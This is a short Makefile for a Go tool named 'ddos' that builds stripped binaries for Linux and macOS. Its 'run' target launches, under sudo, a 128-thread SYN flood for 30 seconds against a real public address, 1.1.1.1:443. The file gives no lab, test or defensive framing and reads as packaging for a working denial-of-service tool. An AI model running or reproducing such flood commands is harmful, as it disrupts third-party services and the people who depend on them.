BINARY := ddos

.PHONY: build run clean cross

build:
	CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o $(BINARY) .

run: build
	sudo ./$(BINARY) -mode syn -target 1.1.1.1:443 -threads 128 -duration 30s

cross:
	mkdir -p dist
	GOOS=linux   GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o dist/$(BINARY)-linux-amd64 .
	GOOS=linux   GOARCH=arm64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o dist/$(BINARY)-linux-arm64 .
	GOOS=darwin  GOARCH=arm64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o dist/$(BINARY)-darwin-arm64 .

clean:
	rm -rf dist $(BINARY)